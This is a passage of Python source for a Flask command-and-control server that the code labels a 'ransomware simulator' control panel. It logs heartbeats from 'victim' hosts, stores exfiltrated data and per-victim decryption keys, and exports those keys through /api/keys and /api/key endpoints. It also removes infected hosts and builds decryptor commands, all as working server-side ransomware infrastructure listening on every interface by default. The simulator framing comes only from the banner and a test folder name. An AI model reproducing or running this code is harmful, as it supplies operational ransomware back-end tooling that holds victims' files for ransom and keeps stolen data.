            tmp = KEYS_FILE.with_suffix('.tmp')
            tmp.write_text(json.dumps(keys, indent=2, ensure_ascii=False), encoding='utf-8')
            tmp.replace(KEYS_FILE)
        except Exception as e:
            log.error(f"密钥备份失败: {e}")


def _load_data():
    """启动时加载历史数据"""
    # 加载主数据库
    if DB_FILE.exists():
        try:
            data = json.loads(DB_FILE.read_text(encoding='utf-8'))
            db.update(data)
            log.info(f"已加载历史数据: {len(db['heartbeats'])} 条心跳, "
                     f"{len(db['exfil_data'])} 条外泄, "
                     f"{len(db['scan_results'])} 条扫描")
        except Exception as e:
            log.error(f"主数据库加载失败: {e}")
    # 加载密钥备份（兜底）
    if KEYS_FILE.exists():
        try:
            keys = json.loads(KEYS_FILE.read_text(encoding='utf-8'))
            log.info(f"已加载密钥备份: {len(keys)} 条")
            # 如果主数据库的心跳丢失了，用密钥备份补回来
            existing_vids = {hb.get("victim_id") for hb in db["heartbeats"]}
            for vid, info in keys.items():
                if vid not in existing_vids:
                    db["heartbeats"].append({
                        "victim_id": vid,
                        "decrypt_key": info["decrypt_key"],
                        "hostname": info.get("hostname", ""),
                        "ip": info.get("ip", ""),
                        "encrypted_count": info.get("encrypted_count", 0),
                        "timestamp": info.get("last_seen", ""),
                        "status": "recovered_from_backup",
                    })
                    log.info(f"从密钥备份恢复: {vid}")
        except Exception as e:
            log.error(f"密钥备份加载失败: {e}")


@app.route('/api/keys')
def get_keys():
    """导出所有密钥（供批量解密使用）"""
    keys = {}
    for hb in db["heartbeats"]:
        vid = hb.get("victim_id", "")
        dk = hb.get("decrypt_key", "")
        if vid and dk:
            keys[vid] = dk
    return jsonify(keys)


@app.route('/api/key/<victim_id>')
def get_key(victim_id):
    """根据 victim_id 查询单个密钥（解密器自动拉取用）"""
    # 先搜心跳记录
    for hb in reversed(db["heartbeats"]):
        if hb.get("victim_id") == victim_id:
            dk = hb.get("decrypt_key", "")
            if dk:
                log.info(f"密钥查询: {victim_id} -> found (heartbeat)")
                return jsonify({"victim_id": victim_id, "decrypt_key": dk})
    # 心跳中没找到，搜备份文件
    if KEYS_FILE.exists():
        try:
            keys = json.loads(KEYS_FILE.read_text(encoding='utf-8'))
            if victim_id in keys:
                dk = keys[victim_id].get("decrypt_key", "")
                if dk:
                    log.info(f"密钥查询: {victim_id} -> found (backup)")
                    return jsonify({"victim_id": victim_id, "decrypt_key": dk})
        except Exception:
            pass
    log.warning(f"密钥查询: {victim_id} -> not found")
    return jsonify({"error": "victim_id not found"}), 404


@app.route('/api/exfil/<int:index>', methods=['DELETE'])
def delete_exfil(index):
    """删除指定索引的外泄记录"""
    if 0 <= index < len(db["exfil_data"]):
        removed = db["exfil_data"].pop(index)
        _save_data()
        log.info(f"已删除外泄记录: {removed.get('victim_id', '?')}")
        return jsonify({"status": "ok", "message": "已删除外泄记录"})
    return jsonify({"status": "error", "message": "索引无效"}), 400


@app.route('/api/victim/<victim_id>', methods=['DELETE'])
def delete_victim(victim_id):
    """从感染主机列表中移除（先备份密钥，再删除心跳）"""
    # 先备份密钥到 decrypt_keys.json
    _save_keys()
    # 找到该 victim_id 对应的 IP
    target_ip = None
    for hb in db["heartbeats"]:
        if hb.get("victim_id") == victim_id:
            target_ip = hb.get("ip")
            break
    # 按 IP 删除所有心跳（同一主机可能有多个 victim_id）
    before = len(db["heartbeats"])
    if target_ip:
        db["heartbeats"] = [hb for hb in db["heartbeats"] if hb.get("ip") != target_ip]
    else:
        db["heartbeats"] = [hb for hb in db["heartbeats"] if hb.get("victim_id") != victim_id]
    deleted = before - len(db["heartbeats"])
    _save_data()
    log.info(f"已从感染列表移除: {victim_id} (IP: {target_ip}, {deleted} 条心跳, 密钥已备份)")
    return jsonify({"status": "ok", "message": f"已移除主机 {target_ip or victim_id}"})


@app.route('/api/decrypt_cmd', methods=['POST'])
def decrypt_cmd():
    """生成解密命令（Web面板调用）"""
    data = request.get_json(force=True, silent=True) or {}
    victim_id = data.get("victim_id", "")
    target_dir = data.get("target_dir", "C:\\RansomTest")
    c2_host = request.host.split(':')[0]

    # 查找密钥
    decrypt_key = None
    for hb in reversed(db["heartbeats"]):
        if hb.get("victim_id") == victim_id:
            decrypt_key = hb.get("decrypt_key", "")
            break

    if not decrypt_key:
        return jsonify({"error": "密钥未找到"}), 404

    # 生成两种解密命令
    cmd_manual = f'decryptor.exe --target "{target_dir}" --key {decrypt_key}'
    cmd_auto = f'decryptor.exe --target "{target_dir}" --from-c2 {c2_host}'

    return jsonify({
        "victim_id": victim_id,
        "decrypt_key": decrypt_key,
        "target_dir": target_dir,
        "cmd_manual": cmd_manual,
        "cmd_auto": cmd_auto,
    })


# ============================================================
# 主入口
# ============================================================

def main():
    import argparse
    parser = argparse.ArgumentParser(description="C2 服务器 - 勒索病毒模拟器控制面板")
    parser.add_argument("--host", default="0.0.0.0", help="监听地址 (默认 0.0.0.0)")
    parser.add_argument("--port", type=int, default=8443, help="监听端口 (默认 8443)")
    parser.add_argument("--debug", action="store_true", help="调试模式")
    parser.add_argument("--password", default=None, help="覆盖配置文件中的登录密码")
    args = parser.parse_args()

    # 命令行密码覆盖配置文件
    if args.password:
        AUTH_CONFIG['password'] = args.password

    _load_data()

    print(f"""
╔══════════════════════════════════════════════════════════════╗
║         C2 SERVER - RANSOMWARE SIMULATOR                     ║
║         命令与控制服务器                                       ║
╚══════════════════════════════════════════════════════════════╝

  监听地址  : {args.host}:{args.port}
  控制面板  : http://localhost:{args.port}/
  登录凭据  : {AUTH_CONFIG.get('username', 'admin')} / {'*' * len(AUTH_CONFIG.get('password', ''))}
  密钥导出  : http://localhost:{args.port}/api/keys
  事件报告  : http://localhost:{args.port}/api/report
  清空数据  : POST http://localhost:{args.port}/api/clear
  数据目录  : {DATA_DIR}

  持久化文件:
    主数据库 : {DB_FILE}
    密钥备份 : {KEYS_FILE}

  等待感染主机连接中...
""")

    app.run(host=args.host, port=args.port, debug=args.debug, threaded=True)


if __name__ == "__main__":
    main()
